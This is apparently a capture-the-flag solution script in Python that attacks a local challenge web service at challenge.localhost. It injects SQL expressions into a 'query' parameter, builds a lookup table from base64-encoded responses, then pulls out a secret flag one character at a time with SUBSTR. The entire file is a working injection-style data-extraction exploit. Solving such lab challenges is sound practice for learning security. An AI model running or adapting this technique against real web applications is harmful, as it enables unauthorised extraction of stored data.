import requests
import string

from base64 import b64decode

url = 'http://challenge.localhost'

def build_lookup_table():
    lookup_table = dict()
    alphabet = string.ascii_letters + string.digits + '{}.'
    for c in alphabet:
        params = {'query': f"'{c}'"}
        res = requests.get(url, params=params).text.split("<pre>")[2].split("</pre>")[0].strip()
        # on convertie de base64 vers hexadecimal
        char_enc = b64decode(res).hex()
        lookup_table[char_enc] = c

    return lookup_table 

lookup_table = build_lookup_table()

flag = ""
index = 0 
flag_found = False

while not flag_found:
    index += 1
    params = {'query': f"SUBSTR(flag, {index}, 1)"}
    res = requests.get(url, params=params).text.split("<pre>")[2].split("</pre>")[0].strip() 
    flag_char_enc = b64decode(res).hex()

    char_found = False
    for enc, val in lookup_table.items():
        if enc == flag_char_enc:
            flag += val
            char_found = True

    if char_found == False:
        print(f"[!] Impossible to retrieve flag[{index}]")
        break

    if flag[-1] == '}':
        flag_found = True
        print(flag)